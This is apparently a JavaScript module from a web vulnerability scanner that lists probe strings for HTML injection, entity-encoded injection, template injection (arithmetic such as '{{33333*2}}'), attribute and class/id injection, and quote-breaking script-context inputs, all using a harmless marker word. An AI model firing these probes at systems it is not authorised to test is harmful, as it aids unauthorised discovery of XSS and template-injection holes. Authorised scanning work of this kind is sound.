class AttacksCleverGirl{

    payloadsXSS;
    static init(){
  
      this.payloadsXSS = [
        // ['test', 'test']
        //
        ["htmlInjection", "<h6>orkelin</h6>"],
        ["htmlInjection", "<b>orkelin</b>"],
        ["htmlInjection", "<a>orkelin</a>"],
        //
        ["htmlInjection", encodeURIComponent("&#x3C;h6&#x3E;orkelin&#x3C;/h6&#x3E;")],
        ["htmlInjection", encodeURIComponent("&#x3C;b&#x3E;orkelin&#x3C;/b&#x3E;")],
        ["htmlInjection", encodeURIComponent("&#x3C;a&#x3E;orkelin&#x3C;/a&#x3E;")],
        ["htmlInjection", encodeURIComponent("&lt;h6&gt;orkelin&lt;/h6&gt;")],
        ["htmlInjection", encodeURIComponent("&lt;b&gt;orkelin&lt;/b&gt;")],
        ["htmlInjection", encodeURIComponent("&lt;a&gt;orkelin&lt;/a&gt;")],
  
        ["scriptInjection", "orkelin"],
        ["scriptInjection", 66666],
        ["scriptInjection", "'orkelin"],
        ["scriptInjection", '"orkelin'],
        // // //
        //
        ["templateInjection", "@(33333*2)"],
        ["templateInjection", "[[33333*2]]"],
        ["templateInjection", "{{33333*2}}"],
        ["templateInjection", "${33333*2}"],
        ["templateInjection", "<%= 33333*2 %>"],
        ["templateInjection", "${{33333*2}}"],
        ["templateInjection", "#{33333*2}"],
        ["templateInjection", "*{33333*2}"],
        ["templateInjection", "%{33333*2}"],
        // //
        ["attributeInjection", "orkelin='test'"],
        ["attributeInjection", '"orkelin="test"'],
  
        ["attributeInjectionClassId", "'class='orkelin'"],
        ["attributeInjectionClassId", '"class="orkelin"'],
        ["attributeInjectionClassId", 'class="orkelin"'],
        ["attributeInjectionClassId", "class='orkelin'"],
        ["attributeInjectionClassId", "class=orkelin"],
        ["attributeInjectionClassId", "'id='orkelin'"],
        ["attributeInjectionClassId", '"id="orkelin"'],
        ["attributeInjectionClassId", 'id="orkelin"'],
        ["attributeInjectionClassId", "id='orkelin'"],
        ["attributeInjectionClassId", "id=orkelin"],
        ["attributeInjectionClassId", "orkelin"],
  
  
  
        ["templateInjection", encodeURIComponent("@(33333*2)")],
        ["templateInjection", encodeURIComponent("[[33333*2]]")],
        ["templateInjection", encodeURIComponent("{{33333*2}}")],
        ["templateInjection", encodeURIComponent("${33333*2}")],
        ["templateInjection", encodeURIComponent("<%= 33333*2 %>")],
        ["templateInjection", encodeURIComponent("${{33333*2}}")],
        ["templateInjection", encodeURIComponent("#{33333*2}")],
        ["templateInjection", encodeURIComponent("*{33333*2}")],
        ["templateInjection", encodeURIComponent("%{33333*2}")], 
      ];
    }
  }
module.exports = AttacksCleverGirl;
  